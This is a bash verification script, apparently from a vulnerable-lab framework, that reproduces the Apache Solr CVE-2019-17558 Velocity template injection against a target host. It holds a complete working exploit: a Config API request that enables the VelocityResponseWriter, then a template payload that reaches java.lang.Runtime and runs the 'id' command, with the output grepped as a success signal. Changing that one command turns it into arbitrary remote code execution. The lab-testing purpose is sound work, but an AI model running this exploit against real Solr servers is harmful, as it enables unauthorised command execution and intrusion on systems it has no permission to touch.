#!/usr/bin/env bash
#
# Ground-truth verification for the solr_cve_2019_17558 native vuln role.
#
# CONVENTION (every deploy_native role ships one of these):
#   Usage:  verify.sh <target_host> [port] [core]
#   Runs the role's ground-truth exploit against a deployed target and greps the
#   response for the vuln's success signal.
#   Exit 0 = exploit reproduced (PASS)   ·   Exit 1 = signal not found (FAIL)
#   Prints one PASS/FAIL summary line (parseable) + evidence.
#
# This vuln: Apache Solr 8.2.0 (CVE-2019-17558) — Velocity template injection.
# The runtime Config API can register the VelocityResponseWriter with
# params.resource.loader.enabled=true; once enabled, a request parameter supplies
# an arbitrary Velocity template, which Solr renders. Velocity templates can reach
# java.lang.Runtime, so rendering one runs commands → RCE. Signal: `uid=` (from
# `id`). The exploit is three HTTP requests: discover a core, enable the writer,
# inject the template.
set -uo pipefail

ROLE="solr_cve_2019_17558"
HOST="${1:?usage: verify.sh <target_host> [port] [core]}"
PORT="${2:-8983}"
CORE="${3:-demo}"
SIGNAL='uid='
BASE="http://${HOST}:${PORT}"

# The Velocity SSTI payload: reflect to java.lang.Runtime, exec `id`, stream the
# output back into the rendered response. Single-quoted heredoc → no shell
# expansion; curl --data-urlencode encodes it.
read -r -d '' TPL <<'EOF'
#set($x='') #set($rt=$x.class.forName('java.lang.Runtime')) #set($chr=$x.class.forName('java.lang.Character')) #set($str=$x.class.forName('java.lang.String')) #set($ex=$rt.getRuntime().exec('id')) $ex.waitFor() #set($out=$ex.getInputStream()) #foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
EOF

# 1) Discover cores (informational — the exploit uses $CORE).
curl -s --max-time 15 "${BASE}/solr/admin/cores?indexInfo=false&wt=json" >/dev/null 2>&1

# 2) Enable the Velocity response writer on the target core.
ENABLE_CODE="$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 \
  -X POST -H 'Content-Type: application/json' \
  -d '{"update-queryresponsewriter":{"startup":"lazy","name":"velocity","class":"solr.VelocityResponseWriter","template.base.dir":"","solr.resource.loader.enabled":"true","params.resource.loader.enabled":"true"}}' \
  "${BASE}/solr/${CORE}/config" 2>/dev/null)"

# 3) Inject the Velocity template that runs `id`.
OUT="$(curl -s --max-time 25 -G "${BASE}/solr/${CORE}/select" \
  --data-urlencode 'q=1' \
  --data 'wt=velocity' \
  --data 'v.template=custom' \
  --data-urlencode "v.template.custom=${TPL}" 2>/dev/null)"

if grep -q "$SIGNAL" <<<"$OUT"; then
  echo "PASS  ${ROLE}  ${HOST}:${PORT}  (core ${CORE}, enable HTTP ${ENABLE_CODE}, signal: ${SIGNAL})"
  grep -o 'uid=[^ <]*' <<<"$OUT" | head -1
  exit 0
else
  echo "FAIL  ${ROLE}  ${HOST}:${PORT}  (core ${CORE}, enable HTTP ${ENABLE_CODE}, signal '${SIGNAL}' not found)"
  echo "---- response (first 300 chars) ----"
  printf '%s\n' "${OUT:0:300}"
  exit 1
fi
